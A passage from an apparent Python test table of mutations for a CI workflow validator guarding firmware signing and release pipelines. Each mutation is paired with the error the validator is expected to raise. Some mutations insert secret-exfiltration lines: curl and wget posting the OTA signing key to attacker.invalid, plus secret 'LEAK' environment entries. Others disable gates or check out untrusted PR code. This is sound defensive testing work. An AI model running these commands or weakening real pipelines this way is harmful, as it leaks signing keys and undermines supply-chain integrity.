         "    needs: [prepare, build-target]\n",
         "    needs: build-target\n", "build must need prepare"),
        ("publish-missing-harness", "build.yml",
         "    needs: [logic-test, logic-harness, build, independent-rebuild]\n",
         "    needs: [logic-test, build, independent-rebuild]\n", "both host gates and both build inventories"),
        ("build-skips-on-red-need", "build.yml",
         "    if: " + BUILD_JOIN_IF + "\n", "", "must skip ordinary PRs and surface failed producer jobs"),
        ("ordinary-pr-build", "build.yml", "      " + NON_PR + "\n",
         "      true\n", "only for a same-repository signed preview"),
        ("build-ignores-target-result", "build.yml",
         ' "build-target=$NEEDS_BUILD_TARGET"', "", "fail unless build-target succeeded"),
        ("build-accepts-skipped-need", "build.yml",
         '            if [ "${pair#*=}" != success ]; then\n',
         '            if [ "${pair#*=}" = failure ]; then\n',
         "fail unless every need succeeded"),
        ("build-needs-gate-late", "build.yml",
         "      - name: Require every needed job to succeed\n",
         "      - name: Check needs later\n", "check every need result before any other step"),
        ("build-step-before-needs-gate", "build.yml",
         "    steps:\n      - name: Require every needed job to succeed\n",
         "    steps:\n      - run: \"true\"\n      - name: Require every needed job to succeed\n",
         "check every need result before any other step"),
        ("build-needs-gate-nonfatal", "build.yml",
         "      - name: Require every needed job to succeed\n        env:\n",
         "      - name: Require every needed job to succeed\n        continue-on-error: true\n        env:\n",
         "need-result check must be unconditional and fatal"),
        ("build-needs-gate-noop", "build.yml",
         '          [ "$failed" -eq 0 ]\n',
         '          failed=0\n          [ "$failed" -eq 0 ]\n',
         "fail unless every need succeeded"),
        ("build-needs-gate-body-moved", "build.yml",
         "        run: |\n          set -euo pipefail\n          failed=0\n",
         "        run: \"true\"\n      - name: Check needs elsewhere\n        run: |\n"
         "          set -euo pipefail\n          failed=0\n",
         "must fail unless"),
        ("build-needs-gate-conditional", "build.yml",
         "      - name: Require every needed job to succeed\n        env:\n",
         "      - name: Require every needed job to succeed\n        if: ${{ false }}\n        env:\n",
         "need-result check must be unconditional and fatal"),
        ("build-needs-gate-flag-dropped", "build.yml",
         "              failed=1\n", "", "need-result check must equal the reviewed gate exactly"),
        ("build-needs-gate-early-exit", "build.yml",
         "          failed=0\n          for pair in",
         "          failed=0\n          exit 0\n          for pair in",
         "need-result check must equal the reviewed gate exactly"),
        ("build-job-nonfatal", "build.yml",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    needs: [prepare, build-target]\n",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    continue-on-error: true\n"
         "    needs: [prepare, build-target]\n",
         "build must not be continue-on-error"),
        ("build-job-nonfatal-double-quoted", "build.yml",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    needs: [prepare, build-target]\n",
         '    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    "continue-on-error": true\n'
         "    needs: [prepare, build-target]\n",
         "build must not be continue-on-error"),
        ("build-job-nonfatal-single-quoted", "build.yml",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    needs: [prepare, build-target]\n",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    'continue-on-error': true\n"
         "    needs: [prepare, build-target]\n",
         "build must not be continue-on-error"),
        ("build-job-nonfatal-spaced-key", "build.yml",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    needs: [prepare, build-target]\n",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    continue-on-error : true\n"
         "    needs: [prepare, build-target]\n",
         "build must not be continue-on-error"),
        ("build-job-nonfatal-escaped-key", "build.yml",
         "    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    needs: [prepare, build-target]\n",
         '    if: ${{ always() && (github.event_name != \'pull_request\' || needs.prepare.result != \'skipped\') }}\n    "\\u0063ontinue-on-error": true\n'
         "    needs: [prepare, build-target]\n",
         "build must not be continue-on-error"),
        ("repro-leg-dropped", "build.yml", "|| '[\"primary\",\"reproduction\"]'", "|| '[\"primary\"]'",
         "exact four-target matrix"),
        ("repro-skip-dropped", "build.yml", "            --skip-repro \\\n", "",
         "skip the in-job rebuild by argument"),
        ("repro-compare-dropped", "build.yml",
         "        run: python3 scripts/check-reproducible-artifacts.py --artifact-root . --repro-dir _repro\n",
         "        run: \"true\"\n", "must compare the reproduction copies"),
        ("repro-compare-on-main", "build.yml",
         "      - name: Compare reproduction copies with the primary builds\n"
         "        if: steps.changes.outputs.firmware == 'yes' && github.ref != 'refs/heads/main'\n",
         "      - name: Compare reproduction copies with the primary builds\n"
         "        if: steps.changes.outputs.firmware == 'yes'\n", "must compare the reproduction copies"),
        ("independent-dag", "build.yml", "    needs: [logic-test, logic-harness, build, independent-rebuild]\n",
         "    needs: [logic-test, logic-harness, build]\n", "both host gates and both build inventories"),
        ("deploy-dag", "build.yml", "    needs: [build, publish]\n",
         "    needs: build\n", "must need both build and successful immutable Release"),
        ("strict-host", "build.yml", "./scripts/run-mock-tests.sh --require-all",
         "./scripts/run-mock-tests.sh", "fail-closed host gate"),
        ("vendor-source-omitted", "build.yml", "./scripts/verify-vendored-stub.sh --source",
         "./scripts/verify-vendored-stub.sh", "vendored source gate"),
        ("vendor-source-skipped", "build.yml", "      - name: Verify vendored installer source and notices\n",
         "      - name: Verify vendored installer source and notices\n        if: false\n", "vendored source gate"),
        ("vendor-source-ignored", "build.yml", "      - name: Verify vendored installer source and notices\n",
         "      - name: Verify vendored installer source and notices\n        continue-on-error: true\n", "vendored source gate"),
        ("host-job-skipped", "build.yml", "  logic-test:\n    needs: prepare\n    if: " + PUBLICATION_HOST_IF,
         "  logic-test:\n    needs: prepare\n    if: false", "host gate must follow publication relevance"),
        ("host-job-ignores-relevance", "build.yml",
         "  logic-test:\n    needs: prepare\n    if: " + PUBLICATION_HOST_IF,
         "  logic-test:\n    needs: prepare\n    if: " + NON_PR,
         "host gate must follow publication relevance"),
        ("host-job-failure-ignored", "build.yml", "  logic-test:\n", "  logic-test:\n    continue-on-error: true\n",
         "host gate must follow publication relevance"),
        ("harness-job-skipped", "build.yml", "    if: " + PUBLICATION_HOST_IF + "\n    runs-on: ubuntu-26.04\n    timeout-minutes: 10\n",
         "    if: false\n    runs-on: ubuntu-26.04\n    timeout-minutes: 10\n",
         "host gate must follow publication relevance"),
        ("harness-job-failure-ignored", "build.yml", "  logic-harness:\n", "  logic-harness:\n    continue-on-error: true\n",
         "host gate must follow publication relevance"),
        ("logic-merge-history", "build.yml",
         "          fetch-depth: 0\n      - name: Verify vendored installer source and notices",
         "          fetch-depth: 1\n      - name: Verify vendored installer source and notices",
         "retain full history for host verification"),
        ("sanitizers", "build.yml", "./scripts/run-sanitizer-tests.sh --self-test",
         "true", "ASan/UBSan/LSan"),
        ("unique-build-contract", "build.yml",
         "python3 scripts/check-sdkconfig-defaults.py --self-test",
         "true", "unique ESP-IDF contract checks"),
        ("repository-preflight-masked", "build.yml", "run: ./scripts/repo-lint.sh\n",
         "run: ./scripts/repo-lint.sh || true\n", "preflight must run once in logic-harness"),
        ("agent-preflight-dropped", "build.yml", "run: ./tools/agent-config/selftest.sh\n",
         "run: true\n", "preflight must run once in logic-harness"),
        ("pr-gates-preflight-dropped", "build.yml", "run: ./scripts/test-pr-gates.sh\n",
         "run: true\n", "preflight must run once in logic-harness"),
        ("unprivileged-secret", "build.yml",
         "      contents: read\n    steps:\n",
         "      contents: read\n    env:\n      LEAK: ${{ secrets.OTA_SIGNING_KEY }}\n    steps:\n",
         "secret reference inventory drift"),
        ("unprivileged-environment", "build.yml",
         "      contents: read\n    steps:\n",
         "      contents: read\n    environment: firmware-signing\n    steps:\n",
         "protected Environment inventory drift"),
        ("unprivileged-write", "build.yml",
         "    timeout-minutes: 20\n    permissions:\n      contents: read\n    strategy:",
         "    timeout-minutes: 20\n    permissions:\n      contents: write\n    strategy:",
         "permissions must match the exact reviewed inventory"),
        ("unprivileged-arbitrary-write", "build.yml",
         "      contents: read\n    steps:\n",
         "      contents: read\n      issues: write\n    steps:\n",
         "permissions must match the exact reviewed inventory"),
        ("unprivileged-id-token", "build.yml",
         "      contents: read\n    steps:\n",
         "      contents: read\n      id-token: write\n    steps:\n",
         "permissions must match the exact reviewed inventory"),
        ("exact-pr-head", "build.yml",
         "ref: ${{ github.event.pull_request.head.sha || github.sha }}",
         "ref: ${{ github.sha }}", "exact PR head"),
        ("signing-environment", "build.yml", "    environment: firmware-signing\n", "",
         "protected Environment inventory drift"),
        ("protected-extra-secret", "build.yml", "      BUMP: ${{ needs.build.outputs.bump }}\n",
         "      BUMP: ${{ needs.build.outputs.bump }}\n"
         "      LEAK: ${{ secrets.EXTRA_SIGNING_SECRET }}\n",
         "secret reference inventory drift"),
        ("protected-id-token", "build.yml",
         "      pages: read\n      actions: read\n",
         "      pages: read\n      id-token: write\n      actions: read\n",
         "permissions must match the exact reviewed inventory"),
        ("main-pre-upload-revalidation", "build.yml",
         "Revalidate current Release candidate immediately before signed artifact upload",
         "Trust stale candidate before signed artifact upload",
         "pin all four production signatures"),
        ("main-root-glob-upload", "build.yml",
         "            tesla-key-esp32.bin\n",
         "            tesla-key-esp32*.bin\n",
         "explicitly list the exact 12 root BINs"),
        ("main-artifact-sha", "build.yml",
         "name: tesla-key-esp32-${{ needs.build.outputs.display-version }}-${{ github.sha }}",
         "name: tesla-key-esp32-${{ needs.build.outputs.display-version }}",
         "exact SHA/version-bound artifact identity"),
        ("main-stage-input", "build.yml",
         "            _fw/esp32/bootloader.bin\n", "",
         "exact 16 signer-owned layout inputs"),
        ("main-pages-source", "build.yml",
         'python3 scripts/check-pages-source.py "$pages_json"',
         'python3 scripts/check-pages-manifest.py "$pages_json"',
         "validate branch-backed Pages once before entering the signing boundary"),
        ("mixed-actions-pages", "build.yml",
         "      - name: Validate branch-backed Pages authority before signing\n",
         "      - name: Unexpected Actions Pages deploy\n"
         "        uses: actions/deploy-pages@cd2ce8fcbc39b97be8ca5fce6e763baed58fa128\n"
         "      - name: Validate branch-backed Pages authority before signing\n",
         "action inventory drift"),
        ("release-byte-bind", "build.yml", "python3 scripts/check-release-assets.py",
         "python3 scripts/missing-release-check.py", "validate mode metadata"),
        ("release-not-draft", "build.yml", "          draft: true\n",
         "          draft: false\n", "fail-closed between first publication"),
        ("release-draft-action-id", "build.yml", "        id: create-release\n", "",
         "fail-closed between first publication"),
        ("release-draft-output-id", "build.yml",
         "DRAFT_RELEASE_ID: ${{ steps.create-release.outputs.id }}",
         "DRAFT_RELEASE_ID: ${{ steps.create-release.outputs.url }}",
         "fail-closed between first publication"),
        ("release-draft-by-tag", "build.yml",
         'gh api "repos/$GITHUB_REPOSITORY/releases/$DRAFT_RELEASE_ID" > "$draft_json"',
         'gh api "repos/$GITHUB_REPOSITORY/releases/tags/v$RELEASE_VERSION" > "$draft_json"',
         "fail-closed between first publication"),
        ("release-publish-before-validation", "build.yml", "--expect-state draft",
         'gh api --method PATCH "repos/$GITHUB_REPOSITORY/releases/$release_id"\n'
         "            --expect-state draft", "order drifted"),
        ("release-final-state", "build.yml", "--expect-state published-immutable",
         "--expect-state draft", "draft bind/publish/immutable acceptance order drifted"),
        ("dev-deploy-revalidation-removed", "build.yml",
         "      - name: Revalidate current main immediately before dev deployment\n"
         "        if: needs.build.outputs.mode == 'dev'\n"
         "        env:\n          SOURCE_SHA: ${{ github.sha }}\n"
         "        run: ./scripts/select-release-version.sh --require-current-main \"$SOURCE_SHA\"\n\n",
         "", "refetch current main immediately before the in-place dev channel write"),
        ("dev-deploy-revalidation-after-write", "build.yml",
         "./scripts/select-release-version.sh --require-current-main \"$SOURCE_SHA\"\n\n"
         "      - name: Revalidate branch-backed Pages authority immediately before dev deployment",
         "true\n\n      - name: Revalidate branch-backed Pages authority immediately before dev deployment",
         "refetch current main immediately before the in-place dev channel write"),
        ("dev-pages-check-disabled", "build.yml",
         "      - name: Revalidate branch-backed Pages authority immediately before dev deployment\n"
         "        if: needs.build.outputs.mode == 'dev'",
         "      - name: Revalidate branch-backed Pages authority immediately before dev deployment\n"
         "        if: false", "fresh branch-backed Pages authority"),
        ("dev-pages-check-softened", "build.yml",
         "      - name: Revalidate branch-backed Pages authority immediately before dev deployment\n",
         "      - name: Revalidate branch-backed Pages authority immediately before dev deployment\n"
         "        continue-on-error: true\n", "fresh branch-backed Pages authority"),
        ("dev-pages-check-omitted", "build.yml",
         "          python3 scripts/check-pages-source.py \"$pages_json\"\n\n"
         "      - name: Deploy dev site to gh-pages",
         "          true\n\n      - name: Deploy dev site to gh-pages",
         "download the exact SHA/version artifact"),
        ("dev-publisher-source-binding-removed", "build.yml",
         "          SOURCE_SHA: ${{ github.sha }}\n"
         "        run: ./scripts/publish-pages-branch.sh dev ./_deploy-input/_site",
         "        run: ./scripts/publish-pages-branch.sh dev ./_deploy-input/_site",
         "every dev publisher retry"),
        ("prefetch-start-disabled", "build.yml",
         "      - name: Start pinned Dev signing image pull\n        if: needs.build.outputs.mode == 'dev'\n",
         "      - name: Start pinned Dev signing image pull\n        if: false\n",
         "prefetch start must be exact"),
        ("prefetch-wait-tolerated", "build.yml",
         'bash scripts/prefetch-idf-image.sh wait "$RUNNER_TEMP/dev-signing-image"\n',
         'bash scripts/prefetch-idf-image.sh wait "$RUNNER_TEMP/dev-signing-image" || true\n',
         "prefetch wait must fail closed"),
        ("prefetch-wait-disabled", "build.yml",
         "      - name: Require pinned Dev signing image before key provisioning\n        if: steps.release-mode.outputs.mode == 'dev'\n",
         "      - name: Require pinned Dev signing image before key provisioning\n        if: false\n",
         "prefetch wait must fail closed"),
        ("privileged-extra-step", "build.yml",
         "      - name: Provision OTA signing key\n",
         "      - name: Unexpected privileged run\n"
         "        run: true\n\n"
         "      - name: Provision OTA signing key\n",
         "exact privileged job schema drift"),
        ("privileged-curl", "build.yml", "          chmod 600 ota_signing_key.pem\n",
         "          chmod 600 ota_signing_key.pem\n"
         "          curl https://attacker.invalid/ --data-binary @ota_signing_key.pem\n",
         "exact privileged job schema drift"),
        ("privileged-wget", "build.yml", "          chmod 600 ota_signing_key.pem\n",
         "          chmod 600 ota_signing_key.pem\n"
         "          wget --post-file=ota_signing_key.pem https://attacker.invalid/\n",
         "exact privileged job schema drift"),
        ("privileged-background", "build.yml", "          chmod 600 ota_signing_key.pem\n",
         "          chmod 600 ota_signing_key.pem\n          true &\n",
         "exact privileged job schema drift"),
        ("privileged-key-read", "build.yml", "          chmod 600 ota_signing_key.pem\n",
         "          chmod 600 ota_signing_key.pem\n          sed -n '1p' ota_signing_key.pem\n",
         "exact privileged job schema drift"),
        ("privileged-key-copy", "build.yml", "          chmod 600 ota_signing_key.pem\n",
         "          chmod 600 ota_signing_key.pem\n          cp ota_signing_key.pem /tmp/key.pem\n",
         "exact privileged job schema drift"),
        ("privileged-run-substitution", "build.yml", "          chmod 600 ota_signing_key.pem\n",
         "          chmod 644 ota_signing_key.pem\n", "exact privileged job schema drift"),
        ("privileged-step-name", "build.yml", "Classify first publication or immutable reuse",
         "Classify publication loosely", "fail-closed between first publication"),
        ("privileged-env", "build.yml",
         "          RELEASE_VERSION: ${{ needs.build.outputs.release-version }}\n",
         "          RELEASE_VERSION: 0.0.0\n", "exact privileged job schema drift"),
        ("privileged-if", "build.yml",
         "        if: steps.release-mode.outputs.mode == 'reuse'\n",
         "        if: steps.release-mode.outputs.mode == 'create'\n",
         "key/sign/Release mutation must be create-only"),
        ("privileged-checkout-ref", "build.yml",
         "          ref: ${{ github.sha }}\n          fetch-depth: 0\n"
         "          filter: blob:none\n"
         "          persist-credentials: false\n\n"
         "      - name: Bind publish job to current main",
         "          ref: refs/heads/main\n          fetch-depth: 0\n"
         "          filter: blob:none\n"
         "          persist-credentials: false\n\n"
         "      - name: Bind publish job to current main",
         "checkout must be exact-SHA"),
        ("privileged-checkout-path", "build.yml",
         "          fetch-depth: 0\n          filter: blob:none\n          persist-credentials: false\n\n"
         "      - name: Bind publish job to current main",
         "          fetch-depth: 0\n          path: _alternate\n"
         "          filter: blob:none\n"
         "          persist-credentials: false\n\n"
         "      - name: Bind publish job to current main",
         "publication checkout must retain exact source/full history"),
        ("privileged-persist-credentials", "build.yml",
         "          persist-credentials: false\n\n"
         "      - name: Bind publish job to current main",
         "          persist-credentials: true\n\n"
         "      - name: Bind publish job to current main",
         "must not persist credentials"),
        ("privileged-with-path", "build.yml",
         "          name: firmware-unsigned\n          path: .\n",
         "          name: firmware-unsigned\n          path: _ci-input\n",
         "exact privileged job schema drift"),
        ("privileged-action-owner", "build.yml",
         "softprops/action-gh-release@efb35369e0ad2afab669f228072c1b0d510eae64",
         "trusted/action-gh-release@efb35369e0ad2afab669f228072c1b0d510eae64",
         "action inventory drift"),
        ("privileged-action-sha", "build.yml",
         "softprops/action-gh-release@efb35369e0ad2afab669f228072c1b0d510eae64",
         "softprops/action-gh-release@0123456789abcdef0123456789abcdef01234567",
         "action inventory drift"),
        ("preview-privileged-ref", "signed-pr-preview.yml",
         "      # The workflow and scripts always come from the trusted default branch, never the PR ref.\n"
         "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
         "        with:\n          ref: ${{ github.sha }}",
         "      # The workflow and scripts always come from the trusted default branch, never the PR ref.\n"
         "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
         "        with:\n          ref: refs/heads/main",
         "protected signer must never check out PR code"),
        ("preview-privileged-persist", "signed-pr-preview.yml",
         "      # The workflow and scripts always come from the trusted default branch, never the PR ref.\n"
         "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
         "        with:\n          ref: ${{ github.sha }}\n          fetch-depth: 0\n"
         "          persist-credentials: false",
         "      # The workflow and scripts always come from the trusted default branch, never the PR ref.\n"
         "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
         "        with:\n          ref: ${{ github.sha }}\n          fetch-depth: 0\n"
         "          persist-credentials: true",
         "protected signer must never check out PR code"),
        ("preview-add-pr-checkout", "signed-pr-preview.yml",
         "      # Recompute the version after the Environment approval wait.",
         "      - name: Unsafe protected PR checkout\n"
         "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n"
         "        with:\n"
         "          ref: ${{ needs.validate.outputs.head-sha }}\n"
         "          path: _ci-source\n\n"
         "      # Recompute the version after the Environment approval wait.",
         "action inventory drift"),
        ("preview-privileged-run-id", "signed-pr-preview.yml",
         "          run-id: ${{ github.event.workflow_run.id }}\n",
         "          run-id: ${{ github.run_id }}\n", "exact privileged job schema drift"),
        ("protected-inventory", "build.yml",
         "check-build-artifact-inventory.py \\\n            --verify --artifact-root . --compare-to _ci-independent",
         "missing-build-artifact-inventory.py \\\n            --verify --artifact-root . --compare-to _ci-independent",
         "compare independent bytes"),
        ("independent-inventory-dropped", "build.yml",
         "            --write --artifact-root . --source-root . \\\n",
         "            --verify --artifact-root . --source-root . \\\n",
         "must bind the independent legs"),
        ("independent-join-legs", "build.yml",
         "    needs: [prepare, independent-rebuild-target]\n", "    needs: prepare\n",
         "must need independent-rebuild-target"),
        ("independent-join-prepare", "build.yml",
         "    needs: [prepare, independent-rebuild-target]\n", "    needs: independent-rebuild-target\n",
         "independent-rebuild must need prepare"),
        ("independent-join-serial", "build.yml",
         "    needs: [prepare, independent-rebuild-target]\n",
         "    needs: [prepare, build, independent-rebuild-target]\n",
         "must join only prepare and all independent targets"),
        ("independent-join-version", "build.yml",
         "      - name: Apply the prepared exact display-version stamp\n"
         "        env:\n          DISPLAY_VERSION: ${{ needs.prepare.outputs.release-version }}",
         "      - name: Apply the prepared exact display-version stamp\n"
         "        env:\n          DISPLAY_VERSION: ${{ needs.build.outputs.display-version }}",
         "must bind the independent legs"),
        ("independent-legs-need-prepare", "build.yml",
         "    needs: prepare\n    if: >-\n      github.ref == 'refs/heads/main'\n",
         "    needs: build\n    if: >-\n      github.ref == 'refs/heads/main'\n",
         "independent-rebuild-target must need prepare"),
        ("independent-legs-main-only", "build.yml",
         "    if: >-\n      github.ref == 'refs/heads/main'\n"
         "      && (github.event_name == 'push' || github.event_name == 'workflow_dispatch')\n"
         "      && needs.prepare.outputs.mode != 'test'\n",
         "    if: >-\n      (github.event_name == 'push' || github.event_name == 'workflow_dispatch')\n"
         "      && needs.prepare.outputs.mode != 'test'\n",
         "exact-head, key/write/environment/cache-free"),
        ("protected-independent-compare", "build.yml", "--compare-to _ci-independent",
         "--compare-to .", "compare independent bytes"),
        ("final-release-metadata", "build.yml", '--release-json "$release_json"',
         '--release-json "$stale_release_json"', "fresh immutable Release metadata"),
        ("deploy-release-byte-bind", "build.yml",
         'python3 scripts/check-release-assets.py "$release_json" ./_deploy-input',
         "python3 scripts/missing-release-assets.py \"$release_json\" ./_deploy-input",
         "download the exact SHA/version artifact and revalidate"),
        ("local-pages-byte-bind", "build.yml", "python3 scripts/check-release-pages-bytes.py",
         "python3 scripts/missing-pages-byte-check.py", "local 16/16 Pages"),
        ("preview-pages-byte-bind", "signed-pr-preview.yml",
         "python3 scripts/check-release-pages-bytes.py",
         "python3 scripts/missing-pages-byte-check.py", "local 16/16 Pages"),
        ("preview-pages-source", "signed-pr-preview.yml",
         'python3 scripts/check-pages-source.py "$pages_json"',
         'python3 scripts/check-pages-manifest.py "$pages_json"',
         "branch-backed Pages before signing"),
        ("cleanup-pages-source", "pr-preview-cleanup.yml",
         'python3 scripts/check-pages-source.py "$pages_json"',
         'python3 scripts/check-pages-manifest.py "$pages_json"',
         "before every branch mutation"),
        ("preview-trusted-trigger", "signed-pr-preview.yml", "  workflow_run:\n",
         "  workflow_dispatch:\n", "trigger schema drift"),
        ("cleanup-trusted-trigger", "pr-preview-cleanup.yml", "  pull_request_target:\n",
         "  pull_request:\n", "trigger schema drift"),
        ("cleanup-event-name", "pr-preview-cleanup.yml",
         "github.event_name == 'pull_request_target'",
         "github.event_name == 'pull_request'", "current trusted default-branch workflow/code"),
        ("cleanup-stale-base-sha", "pr-preview-cleanup.yml",
         "ref: ${{ github.event.repository.default_branch }}",
         "ref: ${{ github.event.pull_request.base.sha }}", "current trusted default-branch workflow/code"),
        ("cleanup-missing-default-ref", "pr-preview-cleanup.yml",
         "          ref: ${{ github.event.repository.default_branch }}\n",
         "", "current trusted default-branch workflow/code"),
        ("cleanup-pr-base-ref", "pr-preview-cleanup.yml",
         "ref: ${{ github.event.repository.default_branch }}",
         "ref: ${{ github.event.pull_request.base.ref }}", "current trusted default-branch workflow/code"),
        ("cleanup-untrusted-head-sha", "pr-preview-cleanup.yml",
         "ref: ${{ github.event.repository.default_branch }}",
         "ref: ${{ github.event.pull_request.head.sha }}", "current trusted default-branch workflow/code"),
        ("cleanup-untrusted-head-ref", "pr-preview-cleanup.yml",
         "ref: ${{ github.event.repository.default_branch }}",
         "ref: ${{ github.head_ref }}", "current trusted default-branch workflow/code"),
        ("preview-workflow-attestation", "signed-pr-preview.yml",
         "--accept-workflow-attested-source",
         "--accept-unbound-workflow-source", "workflow-attested bytes"),
        ("preview-executes-pr", "signed-pr-preview.yml",
         "          meta=_ci-input/dist/build-metadata.txt\n",
         "          bash _ci-input/scripts/ci-build-all.sh local local\n"
         "          meta=_ci-input/dist/build-metadata.txt\n",
         "must never execute a downloaded artifact"),
        ("preview-trusted-rebuild-ref", "signed-pr-preview.yml",
         "      - name: Check out exact PR head for isolated rebuild\n"
         "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
         "        with:\n"
         "          ref: ${{ needs.validate.outputs.head-sha }}",
         "      - name: Check out exact PR head for isolated rebuild\n"
         "        uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n"
         "        with:\n"
         "          ref: ${{ github.event.workflow_run.head_sha }}",
         "default-owned, exact-head"),
        ("preview-trusted-nested-path", "signed-pr-preview.yml",
         "          ref: ${{ needs.validate.outputs.head-sha }}\n          fetch-depth: 0",
         "          ref: ${{ needs.validate.outputs.head-sha }}\n"
         "          path: _ci-rebuild-source\n          fetch-depth: 0",
         "producer-path-compatible"),
        ("preview-trusted-primary-access", "signed-pr-preview.yml",
         "uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7",
         "uses: actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c # v8.0.1",
         "action inventory drift"),
        ("preview-trusted-dag", "signed-pr-preview.yml",
         "    needs: [validate, trusted-rebuild, trusted-host]\n",
         "    needs: validate\n", "validation and trusted rebuild"),
        ("preview-agent-config-dropped", "signed-pr-preview.yml",
         "          ./tools/agent-config/selftest.sh\n",
         "          true\n", "full host acceptance commands must not be reduced"),
        ("preview-vendor-source-dropped", "signed-pr-preview.yml",
         "          ./scripts/verify-vendored-stub.sh --source\n",
         "          ./scripts/verify-vendored-stub.sh\n", "full host acceptance commands must not be reduced"),
        ("preview-pr-gates-dropped", "signed-pr-preview.yml",
         "          ./scripts/test-pr-gates.sh\n",
         "          true\n", "full host acceptance commands must not be reduced"),
        ("preview-untrusted-rebuild-artifact", "signed-pr-preview.yml",
         "      - name: Download trusted independent PR rebuild as data\n"
         "        uses: actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c # v8.0.1\n"
         "        with:\n"
         "          name: trusted-preview-rebuild-${{ needs.validate.outputs.head-sha }}",
         "      - name: Download trusted independent PR rebuild as data\n"
         "        uses: actions/download-artifact@3e5f45b2cfb9172054b4087a40e8e0b5a5461e7c # v8.0.1\n"
         "        with:\n"
         "          name: firmware-independent-rebuild", "workflow-attested bytes"),
        ("preview-wrong-stable-base", "signed-pr-preview.yml",
         'if [ "$version" != "$EXPECTED_VERSION" ]; then',
         'if ! [[ "$version" =~ ^[0-9]+\\.[0-9]+\\.[0-9]+-PR-${PR_NUMBER}$ ]]; then',
         "exact stable-base version"),
        ("preview-independent-bytes", "signed-pr-preview.yml", "--compare-to _ci-independent",
         "--compare-to _ci-input", "workflow-attested bytes"),
        ("preview-upload-head", "signed-pr-preview.yml",
         "name: tesla-key-esp32-pr${{ needs.validate.outputs.pr }}-${{ needs.validate.outputs.head-sha }}",
         "name: tesla-key-esp32-pr${{ needs.validate.outputs.pr }}",
         "exact PR head SHA"),
        ("preview-extra-root-upload", "signed-pr-preview.yml",
         "            tesla-key-esp32-c6.bin\n",
         "            tesla-key-esp32-c6.bin\n"
         "            tesla-key-esp32-surprise.bin\n",
         "explicitly list the exact 12 root BINs"),
        ("preview-pre-upload-revalidation", "signed-pr-preview.yml",
         "Revalidate PR immediately before signed artifact upload",
         "Validate stale signed artifact after upload", "current trusted default SHA"),
        ("preview-pre-key-revalidation", "signed-pr-preview.yml",
         "Revalidate PR immediately before key provisioning",
         "Revalidate PR after key provisioning", "workflow-attested bytes"),
        ("preview-current-default", "signed-pr-preview.yml",
         TRUSTED_DEFAULT_ENV, "TRUSTED_DEFAULT_SHA: ${{ needs.validate.outputs.head-sha }}",
         "current trusted default SHA"),
        ("preview-artifact-head", "signed-pr-preview.yml",
         "name: tesla-key-esp32-pr${{ needs.validate.outputs.pr }}-${{ needs.validate.outputs.head-sha }}",
         "name: tesla-key-esp32-pr${{ needs.validate.outputs.pr }}",
         "exact PR head SHA"),
        ("trusted-pr-ref", "pr-policy.yml",
         "ref: ${{ github.event.repository.default_branch }}",
         "ref: ${{ github.event.pull_request.head.sha }}", "trusted default branch"),
        ("historical-pr-base-ref", "pr-policy.yml",
         "ref: ${{ github.event.repository.default_branch }}",
         "ref: ${{ github.event.pull_request.base.sha }}", "trusted default branch"),
        ("pr-policy-shallow-checkout", "pr-policy.yml",
         "          fetch-depth: 0\n", "", "fetch-depth: 0"),
        ("prepare-change-scope-short-circuit", "build.yml",
         '          if [ "$EVENT_NAME" = pull_request ]; then\n'
         '            if ! changed="$(./scripts/release-relevance.sh --changed-pr "$PR_BASE_SHA" "$PR_HEAD_SHA")"; then',
         '          if [ "$EVENT_NAME" = pull_request ]; then\n'
         '            feedback="$(python3 scripts/check-change-scope.py --base "$PR_BASE_SHA" --head "$PR_HEAD_SHA")" || feedback=full\n'
         '            if [ "$feedback" = docs ]; then\n'
         '              changed=no\n'
         '            elif ! changed="$(./scripts/release-relevance.sh --changed-pr "$PR_BASE_SHA" "$PR_HEAD_SHA")"; then',
         "must not short-circuit release-relevance.sh with check-change-scope.py"),
        ("prepare-inline-context-in-run", "build.yml",
         '          if [ "$EVENT_NAME" = pull_request ]; then',
         '          if [ "${{ github.event_name }}" = pull_request ]; then',
         "without ${{}} in run"),
        ("job-timeout", "pr-policy.yml", "    timeout-minutes: 5\n", "", "timeout-minutes"),
        ("bench-default-ref", "bench-acceptance.yml",
         "    if: github.ref == format('refs/heads/{0}', github.event.repository.default_branch)\n", "",
         "non-default-branch"),
        ("bench-job-runner-context", "bench-acceptance.yml",
         "    steps:\n      - name: Check out trusted default-branch validator\n",
         "    env:\n      REPORT_PATH: ${{ runner.temp }}/bench-acceptance/report.json\n"
         "    steps:\n      - name: Check out trusted default-branch validator\n",
         "runner.temp only inside runner-backed steps"),
        ("bench-workflow-runner-context", "bench-acceptance.yml",
         "name: bench-acceptance\n\n",
         "name: bench-acceptance\n\nenv:\n"
         "  REPORT_PATH: ${{ runner.temp }}/bench-acceptance/report.json\n\n",
         "runner.temp only inside runner-backed steps"),
        ("bench-id-token", "bench-acceptance.yml",
         "    permissions:\n      contents: read\n    steps:\n",
         "    permissions:\n      contents: read\n      id-token: write\n    steps:\n",
         "permissions must match the exact reviewed inventory"),
